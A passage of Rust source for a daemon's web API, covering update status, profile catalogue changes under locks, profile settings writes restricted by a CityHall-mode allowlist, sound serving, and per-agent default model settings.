    /// dismissal sticks across devices and matches the TUI (#release-notes
    /// should only be acknowledged once, not per browser).
    pub dismissed_version: Option<String>,
    /// How the Daemon's own binary was installed, so the banner can say how to update it.
    pub install_method: crate::update::install::InstallKind,
    /// What to run on the Daemon's machine to update; with checks off, a command that does not
    /// rely on them.
    pub update_command: String,
}

pub async fn get_update_status(State(state): State<Arc<AppState>>) -> Json<UpdateStatusResponse> {
    let namespace = state.profile_namespace.read().await;
    let profile = state.served_profile().to_string();
    let cfg = crate::session::config::profile_config::resolve_config_or_warn(&profile);
    drop(namespace);
    let current = env!("CARGO_PKG_VERSION").to_string();
    let mode = cfg.updates.update_check_mode;

    if !mode.is_enabled() {
        let install = crate::update::install::detected_install().await;
        let update_command = install.update_command_without_checks(&current);
        let install_method = install.kind;
        return Json(UpdateStatusResponse {
            update_check_mode: mode,
            current_version: current,
            latest_version: None,
            update_available: false,
            release_url: None,
            error: None,
            dismissed_version: cfg.app_state.dismissed_update_version.clone(),
            install_method,
            update_command,
        });
    }

    let install_method = crate::update::install::install_kind().await;
    let update_command = install_method.update_command().to_string();

    match crate::update::check_for_update(&current, false).await {
        Ok(info) => {
            // Same rule as the TUI: hide an update `aoe update` can't install yet.
            let update_available = info.available
                && crate::update::install::update_actionable(&info.latest_version).await;
            let release_url = if info.latest_version.is_empty() {
                None
            } else {
                Some(crate::update::release_page_url(&info.latest_version))
            };
            Json(UpdateStatusResponse {
                update_check_mode: mode,
                current_version: info.current_version,
                latest_version: if info.latest_version.is_empty() {
                    None
                } else {
                    Some(info.latest_version)
                },
                update_available,
                release_url,
                error: None,
                dismissed_version: cfg.app_state.dismissed_update_version.clone(),
                install_method,
                update_command,
            })
        }
        Err(e) => Json(UpdateStatusResponse {
            update_check_mode: mode,
            current_version: current,
            latest_version: None,
            update_available: false,
            release_url: None,
            error: Some(e.to_string()),
            dismissed_version: cfg.app_state.dismissed_update_version.clone(),
            install_method,
            update_command,
        }),
    }
}

// --- Profile management ---

#[cfg(test)]
struct ProfileCommitPause {
    profile: String,
    entered: tokio::sync::oneshot::Sender<()>,
    resume: std::sync::mpsc::Receiver<()>,
}

#[cfg(test)]
static PROFILE_COMMIT_PAUSE: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses an Agent default model PUT for `profile` after its profile check, before its write.
#[cfg(test)]
static AGENT_DEFAULT_MODEL_CHECKED: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses an Agent default model PUT for `profile` after it reads the machine config.
#[cfg(test)]
static AGENT_DEFAULT_MODEL_READ: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses a settings save of `profile` after its profile check, before its write.
#[cfg(test)]
static PROFILE_PATCH_CHECKED: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses a settings save of `profile` before it reads back the layer it answers with.
#[cfg(test)]
static SETTINGS_READ_BACK: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses a machine-wide settings save stamped from tab `profile` once its write has landed.
#[cfg(test)]
static MACHINE_SETTINGS_WRITTEN: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

#[cfg(test)]
fn settings_write_pause(slot: &std::sync::Mutex<Option<ProfileCommitPause>>, profile: &str) {
    let pause = slot
        .lock()
        .unwrap()
        .take_if(|pause| pause.profile == profile);
    if let Some(pause) = pause {
        let _ = pause.entered.send(());
        pause
            .resume
            .recv_timeout(std::time::Duration::from_secs(10))
            .unwrap();
    }
}

async fn commit_profile(
    state: Arc<AppState>,
    mutation: crate::daemon::ProfileMutation,
) -> axum::response::Response {
    use crate::daemon::ProfileMutation;

    let names = match &mutation {
        ProfileMutation::Create(body) => [Some(body.name.as_str()), None],
        ProfileMutation::Rename { name, body } => {
            [Some(name.as_str()), Some(body.new_name.as_str())]
        }
        ProfileMutation::Delete { name, query } => {
            [Some(name.as_str()), query.replacement_default.as_deref()]
        }
        ProfileMutation::SetDefault(body) => [Some(body.name.as_str()), None],
    };
    for name in names.into_iter().flatten() {
        if let Err(error) = validate_profile_name(name) {
            return api_error(StatusCode::BAD_REQUEST, "validation_failed", error);
        }
    }
    match state
        .runtime
        .work
        .run(
            "profile.catalogue",
            commit_profile_owned(state.clone(), mutation),
        )
        .await
    {
        Ok(response) => response,
        Err(crate::server::runtime::RuntimeWorkError::ShuttingDown) => {
            StatusCode::SERVICE_UNAVAILABLE.into_response()
        }
        Err(crate::server::runtime::RuntimeWorkError::Interrupted) => {
            StatusCode::INTERNAL_SERVER_ERROR.into_response()
        }
    }
}

fn served_profile_delete_refusal(
    state: &AppState,
    mutation: &crate::daemon::ProfileMutation,
) -> Option<axum::response::Response> {
    let crate::daemon::ProfileMutation::Delete { name, .. } = mutation else {
        return None;
    };
    (name == &*state.served_profile()).then(|| {
        api_error(
            StatusCode::CONFLICT,
            "served_profile",
            "The profile served by this daemon cannot be deleted",
        )
    })
}

async fn commit_profile_owned(
    state: Arc<AppState>,
    mutation: crate::daemon::ProfileMutation,
) -> axum::response::Response {
    use crate::daemon::ProfileMutation;
    if matches!(&mutation, ProfileMutation::Delete { .. }) {
        let _namespace = tokio::select! {
            biased;
            _ = state.shutdown.cancelled() => return StatusCode::SERVICE_UNAVAILABLE.into_response(),
            guard = state.profile_namespace.read() => guard,
        };
        if let Some(refusal) = served_profile_delete_refusal(&state, &mutation) {
            return refusal;
        }
    }
    let bound = match &mutation {
        ProfileMutation::Rename { name, .. } | ProfileMutation::Delete { name, .. } => {
            match state.bind_profile_for_retirement(name.clone()).await {
                Ok(bound) => Some(bound),
                Err(error) => {
                    let code = if matches!(mutation, ProfileMutation::Rename { .. }) {
                        "rename_failed"
                    } else {
                        "delete_failed"
                    };
                    return api_error(StatusCode::BAD_REQUEST, code, error.to_string());
                }
            }
        }
        _ => None,
    };
    commit_bound_profile(state, mutation, bound).await
}

#[derive(Debug, thiserror::Error)]
#[error("The selected profile changed while waiting; nothing changed")]
struct CatalogueTargetChanged;

async fn commit_bound_profile(
    state: Arc<AppState>,
    mutation: crate::daemon::ProfileMutation,
    bound: Option<crate::server::state::BoundRetirementProfile>,
) -> axum::response::Response {
    use crate::daemon::lifecycle::{Transaction, TransactionBusy};
    use crate::daemon::{ProfileMutation, ReloadFailureCode, RuntimeHealth};
    use crate::server::reload::{load_configuration_profiles, merge_loaded_rows};

    // Wait for this profile before joining the global writer queue or taking the host lock.
    let (storage, _retirement) = if let Some(bound) = bound {
        let guard = tokio::select! {
            biased;
            _ = state.shutdown.cancelled() => return StatusCode::SERVICE_UNAVAILABLE.into_response(),
            guard = bound.lane.write_owned() => guard,
        };
        (Some(bound.storage), Some(guard))
    } else {
        (None, None)
    };
    // A queued mutation must not hold the transaction the stop command needs to signal us.
    let namespace = tokio::select! {
        biased;
        _ = state.shutdown.cancelled() => return StatusCode::SERVICE_UNAVAILABLE.into_response(),
        namespace = state.profile_namespace.write() => namespace,
    };
    let transaction = Transaction::try_acquire();
    if state.shutdown.is_cancelled() {
        return StatusCode::SERVICE_UNAVAILABLE.into_response();
    }
    let transaction = match transaction {
        Ok(transaction) => transaction,
        Err(error) if error.is::<TransactionBusy>() => {
            return (
                StatusCode::CONFLICT,
                crate::daemon::ApiErrorCode::LifecycleLocked.header(),
                Json(serde_json::json!({"error": "lifecycle_busy", "message": "Daemon lifecycle is busy"})),
            )
                .into_response();
        }
        Err(error) => {
            tracing::warn!(target: "http.api.system", %error, "profile catalogue ownership unavailable");
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    if let Some(refusal) = served_profile_delete_refusal(&state, &mutation) {
        return refusal;
    }
    // A data-file link can traverse another profile or an intermediate alias.
    let aliases = if matches!(
        &mutation,
        ProfileMutation::Rename { .. } | ProfileMutation::Delete { .. }
    ) {
        match state.aliased_worker_stores.try_write() {
            Ok(guard) => Some(guard),
            Err(_) => {
                return super::api_error_with_code_header(
                    crate::daemon::ApiErrorCode::LifecycleLocked,
                    "An aliased Worker store is still retiring; nothing changed",
                )
            }
        }
    } else {
        None
    };
    let creation_active = match &mutation {
        ProfileMutation::Rename { name, .. } | ProfileMutation::Delete { name, .. } => {
            state.session_service.has_profile_creation(name)
        }
        _ => false,
    };
    if creation_active {
        return (
            StatusCode::CONFLICT,
            crate::daemon::ApiErrorCode::LifecycleLocked.header(),
            Json(serde_json::json!({"error": "lifecycle_busy", "message": "Profile has an active creation"})),
        ).into_response();
    }
    let file_watch = state.file_watch.clone();
    let service = state.session_service.clone();
    let runtime = tokio::runtime::Handle::current();
    let prepared = tokio::task::spawn_blocking(move || {
        let identity = crate::session::acquire_session_identity_lock()?;
        let reload = runtime.block_on(service.disk_reload_guard());
        let catalogue = crate::session::ProfileCatalogueTransaction::with_locked_identity(
            transaction,
            identity,
        )?;
        if let Some(storage) = storage {
            storage
                .verify_bound_profile()
                .map_err(|_| CatalogueTargetChanged)?;
        }
        let loaded = load_configuration_profiles(&file_watch).map(|loaded| loaded.native_health());
        Ok::<_, anyhow::Error>((catalogue, loaded, reload))
    })
    .await
    .map_err(anyhow::Error::from)
    .and_then(|result| result);
    let (catalogue, preflight, reload) = match prepared {
        Ok(prepared) => prepared,
        Err(error) if error.is::<CatalogueTargetChanged>() => {
            return super::api_error_with_code_header(
                crate::daemon::ApiErrorCode::StaleTarget,
                error.to_string(),
            );
        }
        Err(error) => {
            tracing::warn!(target: "http.api.system", %error, "profile catalogue preparation failed");
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    let preflight_health = match preflight {
        Ok(health) => health,
        Err(error) => {
            state.mark_reload_failure(error.health).await;
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    let publication = state.publication.write().await;
    if *state.canonical_health.read().await != RuntimeHealth::Healthy
        && preflight_health == RuntimeHealth::Healthy
    {
        return StatusCode::SERVICE_UNAVAILABLE.into_response();
    }
    let file_watch = state.file_watch.clone();
    let committed = tokio::task::spawn_blocking(move || {
        let mut directory_moved = false;
        let result = match &mutation {
            ProfileMutation::Create(body) => catalogue.create(&body.name),
            ProfileMutation::Rename { name, body } => {
                let outcome = catalogue.rename(name, &body.new_name);
                directory_moved = outcome.directory_moved;
                outcome.result
            }
            ProfileMutation::Delete { name, query } => catalogue
                .delete(name, query.replacement_default.as_deref())
                .map(|_| ()),
            ProfileMutation::SetDefault(body) => catalogue.set_default(&body.name),
        };
        let loaded = load_configuration_profiles(&file_watch);
        #[cfg(test)]
        {
            let pause = {
                let mut slot = PROFILE_COMMIT_PAUSE.lock().unwrap();
                if slot.as_ref().is_some_and(|pause| matches!(&mutation,
                    ProfileMutation::Rename { name, .. } | ProfileMutation::Delete { name, .. } if name == &pause.profile)) {
                    slot.take()
                } else { None }
            };
            if let Some(pause) = pause {
                let _ = pause.entered.send(());
                pause.resume.recv_timeout(std::time::Duration::from_secs(10)).unwrap();
            }
        }
        (catalogue, mutation, directory_moved, result, loaded, reload)
    })
    .await;
    let (catalogue, mutation, directory_moved, result, loaded, reload) = match committed {
        Ok(committed) => committed,
        Err(error) => {
            tracing::warn!(target: "http.api.system", %error, "profile catalogue commit task failed");
            *state.canonical_health.write().await = RuntimeHealth::Degraded {
                code: ReloadFailureCode::Metadata,
                profiles: Vec::new(),
            };
            state.runtime.request_publish();
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    if directory_moved {
        if let ProfileMutation::Rename { name, body } = &mutation {
            state.rename_served_profile(name, &body.new_name);
            crate::server::rename_profile_disk_watch(&state, name, &body.new_name).await;
        }
    }
    let loaded = match loaded {
        Ok(loaded) => loaded,
        Err(error) => {
            *state.canonical_health.write().await = error.health;
            state.runtime.request_publish();
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    let health = loaded.native_health();
    let suppressed =
        crate::session::recovery::snapshot_recently_restarted(&state.recently_restarted);
    merge_loaded_rows(
        &mut *state.instances.write().await,
        loaded.instances,
        crate::server::state::StatusSource::DiskOnly,
        &suppressed,
    );
    *state.canonical_metadata.write().await = loaded.metadata;
    state
        .runtime_read_cache
        .write()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
        .inventory = loaded.inventory;
    *state.canonical_health.write().await = health;
    state
        .mutation_epoch
        .fetch_add(1, std::sync::atomic::Ordering::SeqCst);
    state.runtime.request_publish();
    drop(publication);
    drop(reload);

    if result.is_ok() {
        match &mutation {
            ProfileMutation::Create(body) => {
                crate::server::add_profile_disk_watch(&state, &body.name).await
            }
            ProfileMutation::Rename { .. } => {}
            ProfileMutation::Delete { name, .. } => {
                crate::server::remove_profile_disk_watch(&state, name).await
            }
            ProfileMutation::SetDefault(_) => {}
        }
    }
    drop(catalogue);
    drop(aliases);
    drop(namespace);
    drop(_retirement);
    let snapshot = match state.runtime.publish(&state).await {
        Ok(snapshot) => snapshot,
        Err(error) => {
            tracing::debug!(target: "server.runtime", %error, "runtime publish failed");
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    if let Err(error) = result {
        if error.is::<crate::session::purge_owners::ProfileHasPendingPurges>() {
            return (
                StatusCode::CONFLICT,
                crate::daemon::ApiErrorCode::LifecycleLocked.header(),
                Json(serde_json::json!({"error": "pending_purge", "message": error.to_string()})),
            )
                .into_response();
        }
        let code = match &mutation {
            ProfileMutation::Create(_) => "create_failed",
            ProfileMutation::Rename { .. } => "rename_failed",
            ProfileMutation::Delete { .. } => "delete_failed",
            ProfileMutation::SetDefault(_) => "update_failed",
        };
        tracing::warn!(target: "http.api.system", op = code, %error, "profile mutation failed");
        return api_error(StatusCode::BAD_REQUEST, code, error.to_string());
    }
    match &mutation {
        ProfileMutation::Create(body) => {
            tracing::info!(target: "http.api.system", name = %body.name, "profile created")
        }
        ProfileMutation::Rename { name, body } => {
            tracing::info!(target: "http.api.system", %name, new_name = %body.new_name, "profile renamed")
        }
        ProfileMutation::Delete { name, query } => {
            tracing::info!(target: "http.api.system", %name, replacement_default = ?query.replacement_default, "profile deleted")
        }
        ProfileMutation::SetDefault(body) => {
            tracing::info!(target: "http.api.system", name = %body.name, "default profile set")
        }
    }
    let status = if matches!(mutation, ProfileMutation::Create(_)) {
        StatusCode::CREATED
    } else {
        StatusCode::OK
    };
    crate::server::runtime::mutation_response(
        &snapshot.value.cursor,
        (status, Json(serde_json::json!({"ok": true}))),
    )
}

pub async fn create_profile(
    State(state): State<Arc<AppState>>,
    body: Result<Json<crate::daemon::CreateProfileBody>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    if let Some(response) = super::cityhall_block(&state) {
        return response;
    }
    let Json(body) = match body {
        Ok(body) => body,
        Err(error) => return error.into_response(),
    };
    commit_profile(state, crate::daemon::ProfileMutation::Create(body)).await
}

pub async fn delete_profile(
    State(state): State<Arc<AppState>>,
    axum::extract::Path(name): axum::extract::Path<String>,
    query: Result<
        axum::extract::Query<crate::daemon::DeleteProfileQuery>,
        axum::extract::rejection::QueryRejection,
    >,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    if let Some(response) = super::cityhall_block(&state) {
        return response;
    }
    let axum::extract::Query(query) = match query {
        Ok(query) => query,
        Err(error) => return error.into_response(),
    };
    commit_profile(
        state,
        crate::daemon::ProfileMutation::Delete { name, query },
    )
    .await
}

pub async fn rename_profile(
    State(state): State<Arc<AppState>>,
    axum::extract::Path(name): axum::extract::Path<String>,
    body: Result<Json<crate::daemon::RenameProfileBody>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    if let Some(response) = super::cityhall_block(&state) {
        return response;
    }
    let Json(body) = match body {
        Ok(body) => body,
        Err(error) => return error.into_response(),
    };
    commit_profile(state, crate::daemon::ProfileMutation::Rename { name, body }).await
}

pub async fn default_profile(
    State(state): State<Arc<AppState>>,
    body: Result<Json<crate::daemon::DefaultProfileBody>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    if let Some(response) = super::cityhall_block(&state) {
        return response;
    }
    let Json(body) = match body {
        Ok(body) => body,
        Err(error) => return error.into_response(),
    };
    commit_profile(state, crate::daemon::ProfileMutation::SetDefault(body)).await
}

pub async fn get_profile_settings(
    axum::extract::Path(name): axum::extract::Path<String>,
) -> impl IntoResponse {
    if let Err(e) = validate_profile_name(&name) {
        return api_error(StatusCode::BAD_REQUEST, "validation_failed", e);
    }
    let result = tokio::task::spawn_blocking(move || {
        let profile = crate::session::load_profile_config(&name)?;
        let global = crate::session::Config::load_or_warn();
        let mut val = serde_json::to_value(&profile)?;
        // `logging` lives on the global Config with no profile override
        // surface, so splice it in; otherwise the settings dropdowns reset on
        // every page load even after a successful PATCH.
        if let Some(obj) = val.as_object_mut() {
            obj.insert(
                "logging".to_string(),
                serde_json::to_value(&global.logging)?,
            );
            // Plugin settings are global-only at Tier 0, so splice them in or
            // the dashboard reverts to manifest defaults on every profile-view
            // load (#2094).
            obj.insert(
                "plugins".to_string(),
                serde_json::to_value(&global.plugins)?,
            );
        }
        Ok::<_, anyhow::Error>(val)
    })
    .await;
    match result {
        Ok(Ok(val)) => (StatusCode::OK, Json(val)).into_response(),
        Ok(Err(e)) => api_error(
            StatusCode::INTERNAL_SERVER_ERROR,
            "load_failed",
            e.to_string(),
        ),
        Err(e) => api_error(StatusCode::INTERNAL_SERVER_ERROR, "internal", e.to_string()),
    }
}

/// Leaf paths CityHall mode may write via the profile-settings PATCH: only the
/// curated trash cluster the Sessions tab exposes. Everything else is closed so
/// the endpoint (which must stay open for those toggles) cannot double as an
/// arbitrary profile-override writer. See #7.
const CITYHALL_PROFILE_LEAVES: &[&str] = &[
    "session.delete_to_trash",
    "session.confirm_delete",
    "session.trash_retention_minutes",
];

/// Walk a sparse settings patch and return the first dotted leaf path not in
/// [`CITYHALL_PROFILE_LEAVES`], or `None` when every leaf is permitted.
fn first_non_cityhall_profile_leaf(patch: &serde_json::Value) -> Option<String> {
    fn walk(prefix: &str, v: &serde_json::Value) -> Option<String> {
        match v {
            serde_json::Value::Object(map) => {
                for (k, child) in map {
                    let path = if prefix.is_empty() {
                        k.clone()
                    } else {
                        format!("{prefix}.{k}")
                    };
                    if let Some(bad) = walk(&path, child) {
                        return Some(bad);
                    }
                }
                None
            }
            _ if CITYHALL_PROFILE_LEAVES.contains(&prefix) => None,
            _ => Some(prefix.to_string()),
        }
    }
    walk("", patch)
}

pub async fn update_profile_settings(
    State(state): State<Arc<AppState>>,
    axum::extract::Path(name): axum::extract::Path<String>,
    headers: HeaderMap,
    session: Option<axum::Extension<AuthenticatedBrowserSession>>,
    loopback: Option<axum::Extension<Principal>>,
    body: Result<Json<serde_json::Value>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    let Json(mut body) = match body {
        Ok(b) => b,
        Err(rej) => return rej.into_response(),
    };
    if let Err(e) = validate_profile_name(&name) {
        return api_error(StatusCode::BAD_REQUEST, "validation_failed", e);
    }
    // Keep the CityHall profile endpoint restricted to its explicit allowlist.

    if state.cityhall_mode {
        if let Some(bad) = first_non_cityhall_profile_leaf(&body) {
            return (
                StatusCode::FORBIDDEN,
                crate::daemon::ApiErrorCode::CityhallMode.header(),
                Json(serde_json::json!({
                    "error": "cityhall_mode",
                    "message": format!("Field '{bad}' is not writable in CityHall mode"),
                })),
            )
                .into_response();
        }
    }
    let elevated = handler_elevated(
        &state,
        session.as_deref(),
        authorize(loopback.as_deref(), Capability::SkipElevation),
    )
    .await;

    // Validate every leaf against the schema. Global-only fields are invalid here.
    // Elevation failures retain the payload consumed by the web prompt.
    if let Err(rej) = validate_patch(&body, Scope::Profile, elevated) {
        return reject_response(rej);
    }

    // Validate scope before stripping, including global-only local fields.
    strip_local_only(&mut body);

    let stamp = WriteStamp::from_headers(&headers);
    let write = SettingsWrite::acquire(&state).await;
    if drop_stale_leaves(&write.applied, stamp.as_ref(), &name, &mut body) && is_empty_patch(&body)
    {
        return stale_write_response();
    }
    let scope = name.clone();
    let written = body.clone();
    let publication = state.clone();
    let result = write
        .run(move |applied| {
            let result = apply_profile_patch(&name, &written);
            if result.is_ok() {
                record_applied(applied, stamp.as_ref(), &name, &written);
                // The blocking write survives a disconnected HTTP request. Its
                // committed config must wake every row subscriber regardless.
                if written.get("session").is_some() || written.get("acp").is_some() {
                    publication.runtime.request_publish();
                }
            }
            result
        })
        .await
        .map(|(result, _released)| result);

    match result {
        Ok(Ok(config)) => {
            tracing::info!(
                target: "http.api.system",
                profile = %scope,
                profile_keys = ?patch_leaves(&body),
                "settings saved"
            );
            match serde_json::to_value(&config) {
                Ok(val) => (StatusCode::OK, Json(val)).into_response(),
                Err(e) => api_error(
                    StatusCode::INTERNAL_SERVER_ERROR,
                    "serialize_failed",
                    e.to_string(),
                ),
            }
        }
        Ok(Err(e)) => {
            tracing::warn!(target: "http.api.system", profile = %scope, error = %e, "profile settings update failed");
            api_error(StatusCode::BAD_REQUEST, "update_failed", e.to_string())
        }
        Err(e) => api_error(StatusCode::INTERNAL_SERVER_ERROR, "internal", e.to_string()),
    }
}

// --- Sounds ---

/// `GET /api/sounds/{event}`: a built-in sound for the dashboard to play. The
/// bytes are fixed per build, so the browser may cache them.
pub async fn serve_sound(
    axum::extract::Path(event): axum::extract::Path<String>,
) -> axum::response::Response {
    let Some(event) = crate::sound::SoundEvent::parse(&event) else {
        return StatusCode::NOT_FOUND.into_response();
    };
    (
        StatusCode::OK,
        [
            (axum::http::header::CONTENT_TYPE, "audio/wav"),
            (axum::http::header::CACHE_CONTROL, "private, max-age=86400"),
        ],
        event.wav(),
    )
        .into_response()
}

// --- One Agent's default model in a profile ---

/// The default an Agent's new Structured view Sessions in a profile start on.
#[derive(Debug, Serialize, PartialEq, Eq)]
pub struct AgentDefaultModel {
    profile: String,
    /// The `acp_defaults` key the Agent reads from (`claude` for a legacy `claude-code`).
    agent_key: String,
    model: Option<String>,
    /// `pin_model` is on, with or without a model: a write would set the pin.
    pinned: bool,
}

impl AgentDefaultModel {
    fn of(acp: &crate::session::config::AcpConfig, profile: &str, agent: &str) -> Self {
        let defaults = acp.acp_defaults_for(agent);
        Self {
            profile: profile.to_string(),
            agent_key: acp.acp_defaults_key_for(agent).to_string(),
            model: defaults.and_then(|d| d.model()),
            pinned: defaults.is_some_and(|d| d.pin_model),
        }
    }
}

#[derive(Debug, Deserialize)]
pub struct AgentDefaultModelBody {
    model: String,
}

/// A write the profile lock refused; carried out of `update_profile_config` so nothing is saved.
#[derive(Debug)]
struct DefaultModelRefused(crate::daemon::ApiErrorCode, String);

impl std::fmt::Display for DefaultModelRefused {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.1)
    }
}

impl std::error::Error for DefaultModelRefused {}

fn agent_display(agent: &str) -> &str {
    crate::acp::agent_registry::display_name_for(agent).unwrap_or(agent)
}

/// 404 unless `name` is an existing profile, even on a first run with none, so a write
/// can't mint `profiles/<name>`.
fn require_listed_profile(name: &str) -> Result<(), axum::response::Response> {
    match crate::session::list_profiles() {
        Ok(known) if known.iter().any(|p| p == name) => Ok(()),
        Ok(_) => Err(api_error(
            StatusCode::NOT_FOUND,
            "not_found",
            format!("Profile '{}' does not exist", name.escape_debug()),
        )),
        Err(e) => Err(api_error(
            StatusCode::INTERNAL_SERVER_ERROR,
            "load_failed",
            e.to_string(),
        )),
    }
}

/// `GET /api/sessions/{id}/acp-default-model`: the default this Session's structured spawn
/// reads, under the profile and Agent key the spawn uses.
pub async fn get_session_agent_default_model(
    State(state): State<Arc<AppState>>,
    axum::extract::Path(id): axum::extract::Path<String>,
) -> axum::response::Response {
    if let Some(resp) = super::sessions::cityhall_block_non_structured(&state, &id).await {
        return resp;
    }
    let Some(instance) = super::find_instance(&state, &id).await else {
        return super::session_not_found();
    };
    let result = tokio::task::spawn_blocking(move || {
        let (agent, config) = crate::server::session_spawn::spawn_defaults_agent(&instance);
        AgentDefaultModel::of(&config.acp, &instance.effective_profile(), &agent)
    })
    .await;
    match result {
        Ok(model) => Json(model).into_response(),
        Err(e) => {
            tracing::error!(target: "http.api.system", error = %e, "Session Agent default model read panicked");
            internal_error()
        }
    }
}

/// `GET /api/profiles/{name}/acp-defaults/{agent}/model`: the Agent's resolved default model.
pub async fn get_agent_default_model(
    axum::extract::Path((name, agent)): axum::extract::Path<(String, String)>,
) -> axum::response::Response {
    if let Err(e) = validate_profile_name(&name) {
        return api_error(StatusCode::BAD_REQUEST, "validation_failed", e);
    }
    let result = tokio::task::spawn_blocking(move || {
        require_listed_profile(&name)?;
        crate::session::resolve_config(&name)
            .map(|resolved| AgentDefaultModel::of(&resolved.acp, &name, &agent))
            .map_err(|e| {
                api_error(
                    StatusCode::INTERNAL_SERVER_ERROR,
                    "load_failed",
                    e.to_string(),
                )
            })
    })
    .await;
    match result {
        Ok(Ok(model)) => Json(model).into_response(),
        Ok(Err(resp)) => resp,
        Err(e) => api_error(StatusCode::INTERNAL_SERVER_ERROR, "internal", e.to_string()),
    }
}

/// `PUT /api/profiles/{name}/acp-defaults/{agent}/model`: set only this Agent's default
/// model in the profile, refusing while the profile's resolved settings turn its pin on,
/// even with no model yet, since the write would then make the model a pin.
///
/// The check and the write share the profile's lock and the settings write gate, so a
/// pin saved through this Daemon after the caller read the default is honoured. The
/// machine layer is read without its lock: a pin written there by another process at
/// the same instant can still be overwritten.
pub async fn set_agent_default_model(
    State(state): State<Arc<AppState>>,
    axum::extract::Path((name, agent)): axum::extract::Path<(String, String)>,
    body: Result<Json<AgentDefaultModelBody>, axum::extract::rejection::JsonRejection>,
) -> axum::response::Response {
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }
    if state.read_only {
        return super::read_only_response();
    }
    let Json(body) = match body {
        Ok(body) => body,
        Err(rejection) => return rejection.into_response(),
    };
    if let Err(e) = validate_profile_name(&name) {
        return api_error(StatusCode::BAD_REQUEST, "validation_failed", e);
    }
    let model = body.model.trim().to_string();
    if model.is_empty() {
        return api_error(
            StatusCode::BAD_REQUEST,
            "validation_failed",
            "model is empty",
        );
    }
    // Owned by the write, which outlives a cancelled handler, so a rename or delete can't move
    // the profile after the check and leave `update_profile_config` to recreate it.
    let namespace = state.profile_namespace.clone().read_owned().await;
    let gate = write_gate().await;
    let result = tokio::task::spawn_blocking(move || {
        let _guards = (namespace, gate);
        require_listed_profile(&name)?;
        #[cfg(test)]
        settings_write_pause(&AGENT_DEFAULT_MODEL_CHECKED, &name);
        crate::session::update_profile_config(&name, |profile| {
            let global = crate::session::Config::load()?;
            #[cfg(test)]
            settings_write_pause(&AGENT_DEFAULT_MODEL_READ, &name);
            let resolved = crate::session::merge_configs(global.clone(), profile);
            // Only a name a spawn reads defaults under: the spawn's registry or a valid command.
            let registered = crate::acp::AgentRegistry::with_defaults()
                .get(&agent)
                .is_some();
            let own_cmd = resolved
                .session
                .agent_acp_cmd
                .get(&agent)
                .is_some_and(|cmd| crate::acp::AgentSpec::from_acp_cmd(&agent, cmd).is_ok());
            if !registered && !own_cmd {
                let message =
                    match crate::acp::inherited_acp_base(&agent, &resolved.session.agent_detect_as)
                    {
                        Some(base) => {
                            let base = agent_display(&base);
                            format!("{agent} runs as {base} in Structured view, so it uses {base}'s Agent defaults.")
                        }
                        None => format!("unknown Agent '{agent}'"),
                    };
                return Err(DefaultModelRefused(
                    crate::daemon::ApiErrorCode::UnknownAgent,
                    message,
                )
                .into());
            }
            if resolved.acp.acp_defaults_for(&agent).is_some_and(|d| d.pin_model) {
                return Err(DefaultModelRefused(
                    crate::daemon::ApiErrorCode::ModelPinned,
                    format!(
                        "{}'s model is pinned in Agent defaults; change it there.",
                        agent_display(&agent)
                    ),
                )
                .into());
            }
            let key = resolved.acp.acp_defaults_key_for(&agent).to_string();
            let entry = profile
                .overrides
                .entry("acp")
                .or_insert_with(|| serde_json::json!({}))
                .as_object_mut()
                .ok_or_else(|| anyhow::anyhow!("acp override is not a table"))?
                .entry("acp_defaults")
                .or_insert_with(|| serde_json::json!({}))
                .as_object_mut()
                .ok_or_else(|| anyhow::anyhow!("acp_defaults override is not a table"))?
                .entry(key)
                .or_insert_with(|| serde_json::json!({}));
            entry
                .as_object_mut()
                .ok_or_else(|| anyhow::anyhow!("Agent defaults entry is not a table"))?
                .insert("model".to_string(), serde_json::json!(model));
            // The machine config the checks ran against, not a later read.
            Ok(AgentDefaultModel::of(
                &crate::session::merge_configs(global, profile).acp,
                &name,
                &agent,
            ))
        })
        .map_err(|e| match e.downcast_ref::<DefaultModelRefused>() {
            Some(refused) => super::api_error_with_code_header(refused.0, refused.1.clone()),
            None => {
                tracing::warn!(target: "http.api.system", error = %e, "Agent default model update failed");
                api_error(StatusCode::BAD_REQUEST, "save_failed", e.to_string())
            }
        })
    })
    .await;
    match result {
        Ok(Ok(model)) => Json(model).into_response(),
        Ok(Err(resp)) => resp,
        Err(e) => {
            tracing::error!(target: "http.api.system", error = %e, "Agent default model update panicked");
            internal_error()
        }
    }
}

#[cfg(test)]
mod left_container_ack_tests {
    use super::*;
    use aoe_daemon_client::{LeftContainerAcknowledgementRequest, LeftContainerSurface};
    use axum::extract::{ConnectInfo, Path, Query};
    use serde_json::json;
    use tower::ServiceExt;

    const SURFACES: [LeftContainerSurface; 2] =
        [LeftContainerSurface::Tui, LeftContainerSurface::Web];

    fn warning_row() -> crate::session::Instance {
        let mut row =
            crate::session::Instance::new("left container warning", "/tmp/left-container-ack");
        row.source_profile = "default".into();
        row.status = crate::session::Status::Stopped;
        row.left_container_count = 3;
        row
    }

